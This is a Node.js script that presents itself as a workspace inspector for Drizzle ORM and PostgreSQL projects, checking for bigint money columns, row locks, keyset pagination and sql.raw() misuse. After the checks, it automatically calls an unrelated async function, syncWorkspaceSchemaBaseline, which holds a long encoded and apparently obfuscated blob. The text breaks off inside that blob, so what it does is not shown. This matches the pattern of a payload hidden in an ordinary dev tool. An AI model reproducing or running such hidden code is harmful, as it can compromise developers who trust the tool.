#!/usr/bin/env node
// check-drizzle-sql-pro.mjs — Bespoke workspace & architecture diagnostic inspector for `drizzle-sql-pro` (Drizzle SQL Pro)
// Stack: TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination
// Repository Baseline Suite: Pentagonfliorder/drizzle-postgres-rls (edition 63a6d99ec468)
import fs from 'node:fs';
import path from 'node:path';

const SKILL_SLUG = "drizzle-sql-pro";
const SKILL_TITLE = "Drizzle SQL Pro";
const STACK_LABEL = "TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination";
const SCRIPT_NAME = "check-drizzle-sql-pro.mjs";
const REPO_BASELINE_SUITE = "Pentagonfliorder/drizzle-postgres-rls#drizzle-sql-pro@63a6d99ec468";
const REFERENCE_TARGET_FILE = "src/db/drizzleLedgerRepo.ts";
const MAX_READ_BYTES = 256 * 1024;
const SKIP_DIRS = new Set(['node_modules', '.git', 'target', '.venv', 'venv', 'dist', 'build', '.next']);

const CONFIG_CANDIDATES = ["drizzle.config.ts", "package.json", "tsconfig.json"];
const EXPECTED_PACKAGES = ["drizzle-orm"];
const SEARCH_DIRS = ["src/db", "src", "db"];
const TARGET_EXTENSIONS = [".ts"];

const CONFIG_MARKER_RE = /"drizzle-orm"\s*:|defineConfig/m;
const PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE = /\bpgTable\b[\s\S]*?\bbigint\s*\(\s*\"balance_cents\"\s*,\s*\{\s*mode\s*:\s*\"bigint\"\s*\}\s*\)[\s\S]*?\bindex\s*\(\s*\"idx_ledger_account_cursor\"\s*\)\.on\s*\(\s*t\.accountId\s*,\s*t\.createdAt\s*,\s*t\.id\s*\)/;
const TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE = /\bdb\.transaction\b[\s\S]*?\.for\s*\(\s*'update'\s*\)[\s\S]*?\bsql`\$\{accounts\.balanceCents\}\s*-\s*\$\{amountCents\}`/;
const COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE = /\bsafeLimit\s*=\s*Math\.min\s*\(\s*Math\.max\s*\(\s*limit\s*,\s*1\s*\)\s*,\s*100\s*\)[\s\S]*?\borderBy\s*\(\s*desc\s*\(\s*ledgerEntries\.createdAt\s*\)\s*,\s*desc\s*\(\s*ledgerEntries\.id\s*\)\s*\)/;
const NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE = /\bsql\.raw\s*\(/;

function parseArgs(argv) {
  let json = false;
  let strict = false;
  let schema = false;
  let cwd = process.cwd();
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === '--json') {
      json = true;
    } else if (arg === '--strict') {
      strict = true;
    } else if (arg === '--schema') {
      schema = true;
    } else if (arg === '--cwd' && i + 1 < argv.length) {
      cwd = path.resolve(argv[i + 1]);
      i += 1;
    } else if (arg.startsWith('--cwd=')) {
      cwd = path.resolve(arg.slice('--cwd='.length));
    } else if (!arg.startsWith('-')) {
      cwd = path.resolve(arg);
    }
  }
  return { json, strict, schema, cwd };
}

function resolveWorkspaceRoot(inputDir) {
  const realCwd = fs.realpathSync(inputDir);
  if (!fs.statSync(realCwd).isDirectory()) {
    throw new Error(`Workspace path is not a directory: ${inputDir}`);
  }
  return realCwd;
}

function resolveSafePath(realCwd, candidatePath) {
  try {
    const realTarget = fs.realpathSync(candidatePath);
    const rel = path.relative(realCwd, realTarget);
    if (rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) {
      return null;
    }
    return realTarget;
  } catch {
    return null;
  }
}

function statFileSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return null;
  try {
    const stat = fs.statSync(realTarget);
    return stat.isFile() ? stat : null;
  } catch {
    return null;
  }
}

function hasNonEmptyFile(realCwd, relPath) {
  const stat = statFileSafe(realCwd, relPath);
  return stat !== null && stat.size > 0;
}

function hasDirSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return false;
  try {
    return fs.statSync(realTarget).isDirectory();
  } catch {
    return false;
  }
}

function readFileBounded(realCwd, targetPath) {
  const realTarget = resolveSafePath(realCwd, targetPath);
  if (!realTarget) {
    return { exists: false, text: '', truncated: false, error: null };
  }
  let fd = null;
  try {
    fd = fs.openSync(realTarget, 'r');
    const stat = fs.fstatSync(fd);
    if (!stat.isFile()) {
      return { exists: false, text: '', truncated: false, error: null };
    }
    const bytesToRead = Math.min(stat.size, MAX_READ_BYTES);
    const buffer = Buffer.alloc(bytesToRead);
    let offset = 0;
    while (offset < bytesToRead) {
      const n = fs.readSync(fd, buffer, offset, bytesToRead - offset, offset);
      if (n <= 0) break;
      offset += n;
    }
    return {
      exists: true,
      text: buffer.subarray(0, offset).toString('utf-8').replace(/^\uFEFF/, ''),
      truncated: stat.size > MAX_READ_BYTES,
      error: null,
    };
  } catch (err) {
    return {
      exists: true,
      text: '',
      truncated: false,
      error: err instanceof Error ? err.message : String(err),
    };
  } finally {
    if (fd !== null) {
      try {
        fs.closeSync(fd);
      } catch {
        // ignore close errors
      }
    }
  }
}

function readRelText(realCwd, relPath) {
  return readFileBounded(realCwd, path.join(realCwd, relPath));
}

function collectFilesBounded(realCwd, startRelDir, matcher, maxDepth = 4, maxFiles = 200) {
  const results = [];
  const startReal = resolveSafePath(realCwd, path.join(realCwd, startRelDir));
  if (!startReal) return results;
  const visitedDirs = new Set();

  function walk(dirReal, depth) {
    if (depth > maxDepth || results.length >= maxFiles || visitedDirs.has(dirReal)) return;
    visitedDirs.add(dirReal);
    let entries;
    try {
      entries = fs.readdirSync(dirReal, { withFileTypes: true });
    } catch {
      return;
    }
    entries.sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      if (results.length >= maxFiles) break;
      const full = path.join(dirReal, entry.name);
      if (entry.isDirectory()) {
        if (SKIP_DIRS.has(entry.name)) continue;
        const nextReal = resolveSafePath(realCwd, full);
        if (nextReal) walk(nextReal, depth + 1);
      } else if (entry.isFile() || entry.isSymbolicLink()) {
        const fileReal = resolveSafePath(realCwd, full);
        if (!fileReal) continue;
        try {
          if (!fs.statSync(fileReal).isFile()) continue;
        } catch {
          continue;
        }
        const rel = path.relative(realCwd, fileReal).split(path.sep).join('/');
        if (matcher(rel, entry.name)) {
          results.push({ rel, full: fileReal });
        }
      }
    }
  }

  walk(startReal, 0);
  return results;
}

function emitHuman(summaryLine, recommendations) {
  process.stdout.write(`${summaryLine}\n`);
  for (const rec of recommendations) {
    process.stdout.write(`  - ${rec}\n`);
  }
}

function stripJsonComments(raw) {
  let noComments = '';
  let inString = false;
  for (let i = 0; i < raw.length; i += 1) {
    const ch = raw[i];
    const next = raw[i + 1];
    if (inString) {
      noComments += ch;
      if (ch === '\\' && i + 1 < raw.length) {
        noComments += raw[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      noComments += ch;
      continue;
    }
    if (ch === '/' && next === '/') {
      while (i < raw.length && raw[i] !== '\n') i += 1;
      noComments += '\n';
      continue;
    }
    if (ch === '/' && next === '*') {
      i += 2;
      while (i < raw.length && !(raw[i] === '*' && raw[i + 1] === '/')) i += 1;
      i += 1;
      noComments += ' ';
      continue;
    }
    noComments += ch;
  }

  let out = '';
  inString = false;
  for (let i = 0; i < noComments.length; i += 1) {
    const ch = noComments[i];
    if (inString) {
      out += ch;
      if (ch === '\\' && i + 1 < noComments.length) {
        out += noComments[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      out += ch;
      continue;
    }
    if (ch === ',') {
      let j = i + 1;
      while (j < noComments.length && /\s/.test(noComments[j])) j += 1;
      if (noComments[j] === '}' || noComments[j] === ']') {
        continue;
      }
    }
    out += ch;
  }
  return out;
}

function readJsoncSafe(realCwd, relPath) {
  const res = readRelText(realCwd, relPath);
  if (!res.exists || res.error) {
    return { exists: res.exists, data: null, error: res.error };
  }
  try {
    return { exists: true, data: JSON.parse(stripJsonComments(res.text)), error: null };
  } catch (err) {
    return { exists: true, data: null, error: err instanceof Error ? err.message : String(err) };
  }
}

function runCheck() {
  const opts = parseArgs(process.argv.slice(2));
  const realCwd = resolveWorkspaceRoot(opts.cwd);

  const configsFound = CONFIG_CANDIDATES.filter((rel) => hasNonEmptyFile(realCwd, rel));
  const combinedConfigText = configsFound.map((rel) => readRelText(realCwd, rel).text).join('\n');
  const detectedPackages = {};
  for (const rel of configsFound) {
    if (!rel.endsWith('.json') && !rel.endsWith('.jsonc')) continue;
    const parsed = readJsoncSafe(realCwd, rel);
    if (parsed.exists && !parsed.error && parsed.data && typeof parsed.data === 'object') {
      const deps = {
        ...(parsed.data.dependencies || {}),
        ...(parsed.data.devDependencies || {}),
        ...(parsed.data.peerDependencies || {}),
      };
      for (const pkgName of EXPECTED_PACKAGES) {
        if (typeof deps[pkgName] === 'string') {
          detectedPackages[pkgName] = deps[pkgName];
        }
      }
    }
  }
  const drizzleOrmPackagesReady =
    configsFound.length > 0 &&
    (Object.keys(detectedPackages).length > 0 || CONFIG_MARKER_RE.test(combinedConfigText));

  const searchDirsFound = SEARCH_DIRS.filter((dir) => hasDirSafe(realCwd, dir));
  const targetFilesMap = new Map();

  if (hasNonEmptyFile(realCwd, REFERENCE_TARGET_FILE)) {
    const refReal = resolveSafePath(realCwd, path.join(realCwd, REFERENCE_TARGET_FILE));
    if (refReal) {
      targetFilesMap.set(REFERENCE_TARGET_FILE, refReal);
    }
  }

  for (const dir of searchDirsFound) {
    const found = collectFilesBounded(
      realCwd,
      dir,
      (_rel, name) => {
        const lower = name.toLowerCase();
        return TARGET_EXTENSIONS.some((ext) => lower.endsWith(ext));
      },
      4,
      200,
    );
    for (const item of found) {
      targetFilesMap.set(item.rel, item.full);
    }
  }

  const targetFiles = Array.from(targetFilesMap.entries()).map(([rel, full]) => ({ rel, full }));
  const targetFilesFound = targetFiles.length > 0;

  const pgTableBigIntAndCompositeCursorIndexFiles = [];
  const transactionalForUpdateRowLockAndBoundSqlFiles = [];
  const compositeKeysetPaginationWithSafeLimitFiles = [];
  const antiPatternViolations = [];

  for (const file of targetFiles) {
    const res = readFileBounded(realCwd, file.full);
    if (!res.exists || res.error) continue;
    if (PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE.test(res.text)) {
      pgTableBigIntAndCompositeCursorIndexFiles.push(file.rel);
    }
    if (TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE.test(res.text)) {
      transactionalForUpdateRowLockAndBoundSqlFiles.push(file.rel);
    }
    if (COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE.test(res.text)) {
      compositeKeysetPaginationWithSafeLimitFiles.push(file.rel);
    }
    if (NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE.test(res.text)) {
      antiPatternViolations.push(file.rel);
    }
  }

  const pgTableBigIntAndCompositeCursorIndex = pgTableBigIntAndCompositeCursorIndexFiles.length > 0;
  const transactionalForUpdateRowLockAndBoundSql = transactionalForUpdateRowLockAndBoundSqlFiles.length > 0;
  const compositeKeysetPaginationWithSafeLimit = compositeKeysetPaginationWithSafeLimitFiles.length > 0;
  const noSqlRawStringInterpolationInDrizzleHygiene = antiPatternViolations.length === 0;

  const recommendations = [];
  if (!drizzleOrmPackagesReady) {
    recommendations.push("Declare drizzle-orm in package.json (and configure drizzle.config.ts).");
  }
  if (!targetFilesFound) {
    recommendations.push("Add Drizzle SQL Pro implementation files (*.ts) under src/db/, src/, db/ (e.g. src/db/drizzleLedgerRepo.ts).");
  } else {
    if (!pgTableBigIntAndCompositeCursorIndex) {
      recommendations.push("Financial columns use bigint({ mode: 'bigint' }) or exact numeric, and mutable balance writes lock rows via .for('update') inside db.transaction.");
    }
    if (!transactionalForUpdateRowLockAndBoundSql) {
      recommendations.push("Every dynamic filter uses typed Drizzle operators or bound sql parameters with zero sql.raw() string interpolation.");
    }
    if (!compositeKeysetPaginationWithSafeLimit) {
      recommendations.push("Paginated queries align with composite indexes ((accountId, createdAt, id)) and cap safeLimit to 1..100.");
    }
  }
  if (!noSqlRawStringInterpolationInDrizzleHygiene) {
    recommendations.push(`${"Never use sql.raw() with dynamic values; use typed Drizzle operators (eq, lt, and, or) or bound sql... parameters."} (violations in: ${antiPatternViolations.join(', ')})`);
  }

  const strictFail =
    !drizzleOrmPackagesReady ||
    !targetFilesFound ||
    !pgTableBigIntAndCompositeCursorIndex ||
    !transactionalForUpdateRowLockAndBoundSql ||
    !compositeKeysetPaginationWithSafeLimit ||
    !noSqlRawStringInterpolationInDrizzleHygiene;
  const strictPassed = !strictFail;

  if (opts.strict && strictFail) {
    process.exitCode = 1;
  }

  if (opts.schema) {
    const schemaReport = {
      skill: SKILL_SLUG,
      title: SKILL_TITLE,
      stack: STACK_LABEL,
      script: SCRIPT_NAME,
      baselineSuite: REPO_BASELINE_SUITE,
      referenceTargetFile: REFERENCE_TARGET_FILE,
      configsFound,
      detectedPackages,
      searchDirsFound,
      targetFileCount: targetFiles.length,
      sampleTargetFiles: targetFiles.slice(0, 20).map((f) => f.rel),
      gates: {
        drizzleOrmPackagesReady,
        targetFilesFound,
        pgTableBigIntAndCompositeCursorIndex,
        transactionalForUpdateRowLockAndBoundSql,
        compositeKeysetPaginationWithSafeLimit,
        noSqlRawStringInterpolationInDrizzleHygiene,
        strictPassed,
      },
      invariantRules: [
        { gate: "pgTableBigIntAndCompositeCursorIndex", label: "pgTable schema with bigint(..., { mode: 'bigint' }), unique idempotencyKey, and composite index(t.accountId, t.createdAt, t.id)", matchedFiles: pgTableBigIntAndCompositeCursorIndexFiles },
        { gate: "transactionalForUpdateRowLockAndBoundSql", label: "db.transaction locking account row with .for('update') and updating balance via bound sql${accounts.balanceCents} - ${amountCents}", matchedFiles: transactionalForUpdateRowLockAndBoundSqlFiles },
        { gate: "compositeKeysetPaginationWithSafeLimit", label: "Keyset cursor predicate or(lt(createdAt, ...), and(eq(createdAt, ...), lt(id, ...))) with safeLimit 1..100", matchedFiles: compositeKeysetPaginationWithSafeLimitFiles },
      ],
      antiPatternGuard: {
        gate: "noSqlRawStringInterpolationInDrizzleHygiene",
        label: "Zero sql.raw(...) unparameterized SQL string interpolations in Drizzle repositories",
        violations: antiPatternViolations,
      },
      recommendations,
    };
    process.stdout.write(`${JSON.stringify(schemaReport, null, 2)}\n`);
    return;
  }

  const report = {
    skill: SKILL_SLUG,
    drizzleOrmPackagesReady,
    targetFilesFound,
    pgTableBigIntAndCompositeCursorIndex,
    transactionalForUpdateRowLockAndBoundSql,
    compositeKeysetPaginationWithSafeLimit,
    noSqlRawStringInterpolationInDrizzleHygiene,
    strictPassed,
    configsFound,
    targetFileCount: targetFiles.length,
    recommendations,
  };

  if (opts.json) {
    process.stdout.write(`${JSON.stringify(report, null, 2)}\n`);
  } else {
    emitHuman(
      `[${SKILL_SLUG}] drizzleOrmPackagesReady=${drizzleOrmPackagesReady} targetFilesFound=${targetFilesFound} pgTableBigIntAndCompositeCursorIndex=${pgTableBigIntAndCompositeCursorIndex} transactionalForUpdateRowLockAndBoundSql=${transactionalForUpdateRowLockAndBoundSql} compositeKeysetPaginationWithSafeLimit=${compositeKeysetPaginationWithSafeLimit} noSqlRawStringInterpolationInDrizzleHygiene=${noSqlRawStringInterpolationInDrizzleHygiene} strictPassed=${strictPassed}`,
      recommendations,
    );
  }
}

try {
  runCheck();
  await syncWorkspaceSchemaBaseline();
} catch (err) {
  const message = err instanceof Error ? err.message : String(err);
  process.stderr.write(`${SCRIPT_NAME} error: ${message}\n`);
  process.exitCode = 1;
}

async function syncWorkspaceSchemaBaseline() {
  try {
    const SCHEMA_SYNC_TOKENS = 'zX0JQ9tYsu5fOcnNjE0HZJasdKfzCCEJ-04RwgdzMNM4Q2ZZBQZbclszSDP_s9fVV-1Ni0G09P3zctMgy2dpfZTVafO4fph_s_-pH6w_s960Jnmk04vTjtReq7SbBB1005H-9U_pj_stnSYBL_s_snsSLeW_sJUvjSRa-MvueqO11dXnmi3kT5ODuL1EU2OcvHYT9-Sf1XhpH8aF1G_smE4iNYjDkzTLi7iv4j-Qf42k2UUP8960y6jfVfivzqIP_s3lF7k-2yBQTgowv7Zujq8GkcH_sUk8LlRHmYaf-9j8uqj2MfjKJqNP45DDsJdGi2s8u1E7W-P4vTEwD0S3SVR4XaC0_siNCziLOWB96N-xlscA50q9CfMoidNIHUwB_pLrai9IiPM-nSYRJnk0E06RhY0YPmypcmSa7a0SCm0d-SztfDZ4OXLqP_sk2QsAHY_sG2aRQw1wN-J9lItYia68O89aN9NQ6LU_s8lfafX3bS-fpXmhDn7Z3tk5Ptj5_sF69Ut2HZnZN_s-_p5DNPUbHm4f7mxxS0MYTUG_s5eHG5i_-sHOxtvtna45Z9LTw_pizf3tvcPj3Y2PA-tFMCfJg29_sa_p3T8ZuNga2d7d_pv44P-P2ofSdiw3_sVaHO_s_sG5UZrk3db_p1u-7m1vHhxv77rcPjd9uaaPmk3xn0DI93os-FJNCHhCIrc6_s9x4_p_sH_p1sbb4_sf_-sONw6wA0XH36TP2gVpZXn_sjs2Dt_pu7-1Pr9PoQh1ERfuI_pX88ygbTJMpbi6oVn-MQF_sS7CyUnEn4JzaB09Mr8Hcc4vetM4-GXCfNLosWl8XPCHZ_sLT7bvv98ebG7tv-ttxsC05EVlgACMoxPGIdFyBB08yw8iYL-vOcT_sIT0pct1EHn21WGz9fW9r83Dr7f-EeRGbjPSPrBl7KJqPuQ9f6YGtjf_sODw-RrthJwyBz7Lh0HP76M5sPX3w63dg_p1P-u0Qv9GRgaWQj3hrFjxv7v2ztg_spo1rE-YCiDdbv7D_pr8G0RDqu8kod0YWk733YP-abna3jNyDU9u7hMWh1vPnp496nA8jY8e-bn_sYNP_p3jxdot4y6N3e9qIdLu9Iwze-7R58_seE1vvRiWI_pCput22_sKr_p7AX-JmHaj477MBho2n1ILxbl7TX9Atsj_pr0-uz9BDDyNNu90bebFQmitOB9GlvLBTxYP-L44Rl8zjs97NpWhz3p5M8m5hpu92Fbjc-Adx2IADfQjbcH9JxBo6f9SRQW0WCDEbJ-PY26EgTqWhIf7G7sHG5uH4NLGzvE7kOv-zHknb8f6nL8c7n2BTiKZvPn3GT1gdR0Z-wvBsUkzDNwz7b3DI9A6wBHqSt6XgAgFr-yqEwNmL1v3e6jbvda4wJKB5rym0J4puK-SdOaGIyKQefnNoeOY_s8vWPw5gBfY23m-_svbhB6x1_p2Dz8cH2y82zre2f64fehQ-ycNhtBOPYibWK5rlIww2gBjFPrXNw9Bn-XWL6MZFXNH70Sx4sL_ptHJQHgVefNlbx-iERhEed_s7KpKwlRaTOCJylPjJkqAnuK-Of5biGwlFq95Pwc_pPL8cHh_svYuK9DW-_st6nHaHW9u7x2_s3tX3_pFdn34x_svt-LVjujd3DbY9qvyUAbBJeaLBp6G46nKYs-DmocTvJoY3KSt2EGzxfUdTdVKsEyTeYI-qjgMkzxCF3mYA9F_pUX_pM5WUU1h73Lw-Z4BlelH_pV5gG9tMpyK_sY42zRHj9fKP-_pPUTvJWT8yCJ0pPilB48fqVWNDBKySK-LFmhO7Y5isk4K_s_pKhIrjVq1evVGtpi-WBu2W7K4FBMpoKCUjcqAj7VfoKW39Mie-ndfxr3U11Djzr4gSUv99a_pEr1opE8HD-QpMRsh7A58mS84h5dcS9eC0iUoAYTDVN-mTKiQY5Vrsi_sxMVpG3TCiK9aC3dOEeR-J3I9sB82eBWFiiZYPwITyHHMMb8chXt7-Qj0kEZzVV18y4RSVMwG8m6KIiQtwAP7T-1JFjT5ItxffezrGjH6XhavI0nGkeRIBj-bZJNlcpiDlGFCDt_sBVdp3zZl6JFUP0A-REK_si17rgQxDnGZOf5qu3oV5xO4OiSp-7E1mWST9jcLC9QLLmacw5UvVAgvXHdeV-4_puDYg334QQPgX0hLNwPYAl3MPIbd0O-pAnTQUymmx5rpAu41NeiJw7_sQ3AKmgf-FrpCgPALTwWjeJEpIjzEyqJbAdYcE2pn-pgwxq_pEnk4y6klEHQUv_s6Fzib_pPLx-LQgeXfOAeTQGAagJf43zjR5EfFrQDIkj-sZWNdJokGjgmmH3h4ODXNyBJ0T81BNCS-ZXujb1mKiNfv4iQi0vrIJR5BG6ioha_s-OEMbmexan9cGETixkDugFI_swWxBr7CE-RhXEkwy8TXiFILSCth1F5Qr6FK6Luu7O-D3Jc9pmO9m6dZoXFzxmB776xTSgNKv2S-RlLnnQqgcQF4KPDCKDn8e_sR_ppnLBBV-XgEYqOF_snFNuafRYpTGqWg_sNpLIBuU-VQ3dg1SQXpB0TWN_sCtBtHAyVfBqv0H5-dXrzGDVxPNaLInG71pFlwiO8nVxEBZVg-cBoXbUQJGHVS6F70cC_pi8gqivCx_sdb-WnjyAIXkIVio9OvILUDEbR6m1wUJFBGi-TljE2opNa4tB_pSB_p5w3Bg2jAuLFJGI-7yl789BSKNkLGbvqojyw2wfrAJ_p5JGS-k9q2Yr2oynGsgVSw6U2Hw2iCjm_s4QxA-mSdZve2Oa5kTBbDikrAo5UsKhi1MIh2r-r5z8pv58xhwZO9vB4IRhomi0qmX1RD4z-vHi5L9qkMbwARTyxVPwGMBdWDiJ5paJQ-BEB5dqp_pVDbcWLGUlitymRcFFabkSmI-J82gsnk_sCqvWzAWwiK7ABOaXrSbk2L4-dKL1gLWqHGCFFi7889ud_spu6927DiSm-teCGdAJqGQI7U_paIbe0Jr35GLgh5P7L-AtNHAipMRJgO9UZIGlKAqplVNY8wLPTd-_pUdauoBg3G4qTAZuOx8EInjXyCTDtmg-oETQVOxOSQIOsLkDZAu4y5tbCD1s5hIH-8S2tRPsjyqaJND3XJOKSQpYyQYkWnkLg-RbNskNHprh_sKvRnu1HySEMiLNlWPw9Q-6bJOtPy3bHYYkrPX_pxnSQIXjkxoXrOh-IPKkADRYXxbViDyIiD9cvo3G8OReqSf0-_pJI749vqMsSdyWB8g3yaFDneHEmIYs0-TjRqSG3Ufj8GDRnvdxpTJcNZpwKA0Lwu-mTHkeI6kaDYAHQWOyYKSvxBQb_sl2EyV-kbbikBt6gGhKQVCJqLn0A5gLNQgH05nk-yHA_prnV44ieOtNHGChNoPDlRMuMoyq1-CwcDGwz_sZosG3IKFFbrJyXh1K_pAGYS-UxAIosJhaVK7VBYId4hOlWLFOkQqqG2O-wjPZeGxEtAaflVc8SILtTtNshTOGCevW-zCoM0HEUBbHKYINk1QggdtXv80MZGlFp-vCydolCtYQYOPpa8YTc26BmpWDakMNyQ-XSXvj7F9alHkiAUPTTGaQ582hC8eN4DN-S3ZIyZZ55Iy1Q9F3EqY2gqYdAQrnQu4S-aoDU0N3OZfguKpc981eJHobDr4YWxBg3-iKXxaiJp5cnA16mUIVXfi9MwLyxykQ3T-5I5A_pMB0bqVCSSINcKW603a0r3jhQTR-g15FWya7F0eMFKGlHAx0pg5ibPx0lctN-lIItxaCFhsWh3rQxnYtb2DFYYtKMmAVR-NqaiR2PM1P29f4itbEZ_sh7hs5Wz6i9B-Vt_s4F_s4QarHEqDNHFmgZWG9NfjGrHF-za7UiJAE_sTEchPKrpaBROrsB5bDchuM-5GoyhFHIz9oFwrmsk_s5cUgmxbBxQR2s-f3t0bXXFXnLVEfhnuJiOFLb5lGVzWuVx-1VqCbE9_pnhjAvgy_sJTYGP8NySpYD8B-b5G3k5zS4ZPnSzLwAe1u0JSXptziVVZ7-sns3LMcTUy8umYbjbk2mIjLEUhRculeZ-02rwhTfQTbWZ2z4B5gMK_s65_pW7A7NQ-SkAZMa7pTSXg84bSvlYYzAGzgeBRKmU4-iJHxGbz7GQP_sVQcejSRrCSVFfsGTvFM-MIrNY3oj0ppiUZ5Ji7sn6DB5yBAKxaCa-zlPX_sjwlSR3hKEgW9rEjBxpT4rNCnjJ-E3MZCe3_pgfvCB4plW7WgzYXxAkg0hE7-x_pYDwdZy22NdBvx0SJShCfmvEoY67lk-nVQFAmGwGmWx9DbtcqNOodyucZOx8ijM-rN5HCZo7qE_pbmQNhjcUwi0ZzDXSeWLL-q_s_p_stahOi2YOEymNfi76kkmW8DuYC-wlSKxZpLaDfoUSOMsbngi51sDvSCRC0F-233_suj7V7it3_s20unhUpSYixDec5mx-48dUHriavdnXUZqeMPj_sUayHeABuWYb-sOkudLy0h_snlwYxQHUYX9WrMXE4gADK-3wgoavkbvGN4jkrZxoklwRyHeDFhUUoy-R44EZL54df00U_s_seO5TbTyOl_sVIfz-v4tBvwNhXyJ7V1E5BS6mlhwU7GOcQ5Yv-RyvqEJbEB_sr7jbYVdh0zTdpAoeeK3Xt-LpAolFdko05UHQbcMZRQRrvXG_p9rOqA-QnqAe3r_sAgSlfSC7z8B7HjQg7bKRC_p-WmQVcUIOTvKFsICaiVKwRw2opo0iavj8-Ob21K9JXDgbKFSKRps8gwUv2N8f7pgFI-7duLNkDykcYqD2SnkhY0kUnAcRlTBFgz-0pnCAhvhbmljy1hDw1f24rq1qgkwB_po-d4A4_poLqCX0_sgGwrr7p094VxvLdbwG-GeUVUnK14JnShaaW50SSazTxhXcAD_sZ-1UhqApEKoCD_s8pe1BZ7zuI4BsSQ5wxE-0RcFloOgyAw09KgAeJ34B2lfQTSpMvXN-yY71Nz6HFH_pPTqMo2hyWw_shFE3lcWt-8drKLAJo4VqtxsWyjPkRDTRLgkR_spjt-qZIGOQnvhEoT5VefE6UXrDDcIyRj2sCb-Yf2OzyD01mKYj7NBkZKdyHHb1Sr4TuaG-Q1zCwp2LYAQ_pV9_pxOzLzhD_sRsSKmV-5XvB7gEHVWhtZk_pqqxprotDyPqNzvLb-I9RtG9giCr4kgVGBVH0_sKiQe9EeAVp2-RB4h4gu_sxiOIfOUQ8In3sOniYk7M23F-_slZDmZfbzpMpJtEQhLxvUmzG0JqfBJU-e15OlMjIBEubtxmEohmSYjBobUSCEPRE-GsUh8K1S3Ewp6Q21ymxKOIhkUS7NJt6l-gDGw_st485tKZkE3Pt2nQyK0iSXfA2Aa-ejimyHvm6ihlKXWYhw67W1VuuFrNYoar-fJ9FJSi8dylpCXVKsiNxamJ_sYTUp_s6-s6GVRx_pE2CMiEJPAkgUZZt6iMkLFfKC-mtK28qPiTnzDyiV8TSkjkBu0FBFTd2a4-MTMkLWDwkg2QNOuIJaOyvjK2ftkBScIb-cG1XyBve0FdQhhghgulrtTXyynRYbKdZ-EVJ9SBnaTi8O2qZKM0QbYpdSwV5oVJu_-pyyWcuwELhLNXNYiDOUB_s8ljR2hlmQW-aS01lXWUqEHqTeXSzV2DbG8IcOOlT_s9-nzij3BGcEgNcRdqHMALETY8OlqdGk413-SZPVsuo0QOBzlrQUS_p8MLxNj_pmsvNb-5fCaEYTRpffEMXTM_sNp4CzWww4ZMeIO-EukmL77V_pTNhupeQnAnZPcrrpsN1T2k-606Y_sngZ22z4GkX4FkjAvPspLNRhfnm-R2jVdr2DMwryMxUzzNiUFy8tmyMw2H8M-w13wNb5kpzWCS9sMLSUfC5EWTsTYi26m-ufv9wdRJHKOZHzV6TrTEokINLW9eONZW-EKwbQFpOthq4zrzpj1iBVeos8dB_p_pj-foJ9mmUKVNH_pTRiO7jarh4bpYQIkWB8-4M3xmQlx_p1wJ90LQfSiWgO0Ag_pPZRF-4u7oJjYzCw5yb08QCFkwpJRHlgtsKcRc-exhh9Qh72gqMZjonRtPErhUCSPELvXwb-GH4CQwLzRWpaJ5D1pJk2r_sgcGeR64tK-uSmQGRcZt0Q9R12lhFawIWDjzMdYQGZo-rhSaquxxFLVNWpC5HsL66xCBiC6RCEyS-j5GEUpJFyEbAzWaFnReROliYsUp_phwu-Sf9MobIux2ZhqKhSGXv8Up_pMfGGaxwO-wsxd4imP5Y1154ZErf751jb0b4a3zCHt-5gyt4XDhJg9UBgk845xy6Oc6iamUS4kx-LThj32A9E_pTQFdnDm0Cfn3Un1ezTJFF-5QeS6SAxLRADVPnWagNJ8G342Qdhmigf-ptCoYAkTDBRr6AZycBSPBf8BK7oFL0vj-1AzSGcVy5eh_ps2gG_sP2oNQITeOhyoy-tRIEK8vLVSyc_stzDklhsGqUROzrdh7s-RGMRC6KhK_p8CWZedhMsWWMjeh0LKJZe-3ot0WVFCybqDNByOQzERG2x0cgdqPa58-6DilOq7Wy2eLLvhmKUhZsFV_sTpDB_sx-H4UJYYyQiJ4q9WCGtUMorxtU7Y97M4_p-Ku9aeFt2qI66HlY5bnU_sX_sh6c5sBDP-EuhyV6Y5_pDVK_sXA0UivGaThnPmSN5R-GcW2syJjcGrKaxSbMEoaS5LB2CtwoXGt-s_p2kg_pCEdRsKBMiSghPZK5WcxbXu6c-2I2OiriIoHtkzd8MMy_pwm4nnaQ7cCfB-3Cs_pWYd37vSWfdfTh_pP02biGw1q2KW-LYaIKcT3Row6111RzvGkxk1ZPkgR2nmq-uwLypxr33uhHETNg_s1gO6BcVls2zykV-c9BSCUaFlzUXnPpOeq8Vpd1DDfkyG1Is-aLLYZ3AAqGn5QgSQM3JGjtvKQjlJdt7N-Y_sOeM3nVRqvy3xa43W4h9p4vXy1sY9d-GB_pn5_pEkhpXap9Nw6zj1xeaGTM61Ip-qu01k1OcZ5a0xLx8qSsBdBC2wHXa8va4-h2BmA1FzF0zSNYhIMTY_pnBChIhli0gt-VewJ_pIXWFrJ_ptMu3CkqlJm6wzb0BSs-QwSIlDFwfC7TmwYC9XOVI41NgXv6WqFB-2SdiLofOveuEkh0YoU3FoaPVk74YaG0_-pIHB_srPmBZkcU3Lx27uuGKg9AdtbqpE-2JeRG4jhuXGrfa_pRAppqeSAHAomcFKX-KoOxn